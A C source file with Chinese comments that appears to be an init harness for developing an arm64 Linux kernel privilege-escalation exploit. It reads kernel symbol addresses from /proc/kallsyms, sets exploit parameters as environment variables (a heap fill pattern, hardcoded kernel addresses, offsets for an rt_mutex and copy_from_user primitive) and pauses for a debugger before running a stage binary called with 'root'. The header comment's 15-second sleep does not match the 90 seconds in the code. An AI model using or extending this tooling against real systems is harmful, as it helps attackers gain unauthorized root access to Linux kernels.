/* t81: gdb 测量 init —— 睡眠 15s 留出 attach 窗口，然后跑一次 stage（不触发）。
 * 目的：在 gdb 里抓 task_blocks_on_rt_mutex 的 $x1（waiter 地址）
 *       与 __arch_copy_from_user 的 $x0（264B 拷贝落点），相减得到真实 g_soff_base。 */
#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <fcntl.h>
#include <unistd.h>
#include <sys/mount.h>
#include <sys/stat.h>

static unsigned long ksym(const char *n)
{
    FILE *f = fopen("/proc/kallsyms", "r");
    if (!f) return 0;
    char line[256], name[128];
    unsigned long a;
    while (fgets(line, sizeof line, f)) {
        if (sscanf(line, "%lx %*c %127s", &a, name) == 2 && !strcmp(name, n)) {
            fclose(f);
            return a;
        }
    }
    fclose(f);
    return 0;
}

int main(void)
{
    mkdir("/proc", 0755);
    mkdir("/dev", 0755);
    mount("proc", "/proc", "proc", 0, NULL);
    mount("devtmpfs", "/dev", "devtmpfs", 0, NULL);

    unsigned long text  = ksym("_text");
    unsigned long itask = ksym("init_task");
    int fd = open("/dev/console", O_WRONLY);
    char b[256];

    snprintf(b, sizeof b, "[t81] _text=%lx init_task=%lx\n", text, itask);
    if (fd >= 0) { ssize_t r = write(fd, b, strlen(b)); (void)r; }

    snprintf(b, sizeof b, "0x%lx", text);        setenv("G12_TEXT_BASE", b, 1);
    snprintf(b, sizeof b, "0x%lx", itask + 0x6D0); setenv("G12_FLOCK", b, 1);

    setenv("G12_FL_IN_STAMP", "1", 1);
    setenv("G12_R1ONLY", "1", 1);
    setenv("G12_STAMP_SM", "1", 1);
    setenv("G12_TAGS", "1", 1);   /* 264B conflates: TAGS 优先级最高，copy 必发生 */
    setenv("G12_FILL", "0x4141414141414141", 1);
    setenv("G12_T2_FOREVER", "1", 1);
    setenv("G12_TASK_ABS", "0xffff000009142600", 1);
    setenv("G12_R1_PC", "0xffff000009142be8", 1);
    setenv("G12_R1_RIGHT", "0", 1);
    setenv("G12_R1_LEFT", "0xffff000009142600", 1);
    setenv("G12_HIST", "1", 1);
    setenv("G12_SKIP_LEAK", "1", 1);
    setenv("G12_NO_TRIGGER", "1", 1);
    setenv("G12_SOFF", "0x80", 1);
    setenv("G12_ATTEMPTS", "1", 1);

    {
        const char *m = "[t81] sleep 90 (gdb window)\n";
        if (fd >= 0) { ssize_t r = write(fd, m, strlen(m)); (void)r; }
    }
    sleep(90);

    char *argv[] = { "/gl12g", "root", NULL };
    execv("/gl12g", argv);
    return 1;
}
